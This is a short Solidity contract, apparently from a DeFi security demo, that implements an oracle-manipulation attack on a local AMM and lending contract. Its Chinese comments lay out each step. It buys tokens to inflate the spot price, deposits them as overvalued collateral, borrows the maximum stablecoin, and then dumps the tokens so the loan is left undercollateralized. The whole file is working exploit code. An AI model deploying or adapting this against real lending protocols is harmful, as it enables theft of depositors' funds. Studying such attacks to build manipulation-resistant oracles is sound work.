// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "./AMM.sol";
import "./Lender.sol";

// 鲸鱼攻击者：拉价 → 存抵押 → 超额借款 → 砸盘 → 违约套利。
contract OracleAttacker {
    AMM public amm;
    Lender public lender;
    IERC20 public tok;
    IERC20 public usd;

    constructor(AMM _amm, Lender _lender, IERC20 _tok, IERC20 _usd) {
        amm = _amm;
        lender = _lender;
        tok = _tok;
        usd = _usd;
    }

    function attack(uint256 usdToPump, uint256 tokToDeposit) external {
        // 1. 用 USD 买 TOK，拉高现货价
        usd.approve(address(amm), usdToPump);
        uint256 tokBought = amm.swapUsdForTok(usdToPump);

        // 2. 存入（部分）TOK 作抵押 —— 此刻估值虚高
        tok.approve(address(lender), tokToDeposit);
        lender.deposit(tokToDeposit);

        // 3. 按虚高估值借出上限 USD
        uint256 max = lender.maxBorrow(address(this));
        lender.borrow(max);

        // 4. 把买来的 TOK 砸回去，价格回落 → 抵押物缩水
        tok.approve(address(amm), tokBought);
        amm.swapTokForUsd(tokBought);
    }

    function usdBalance() external view returns (uint256) {
        return usd.balanceOf(address(this));
    }
}
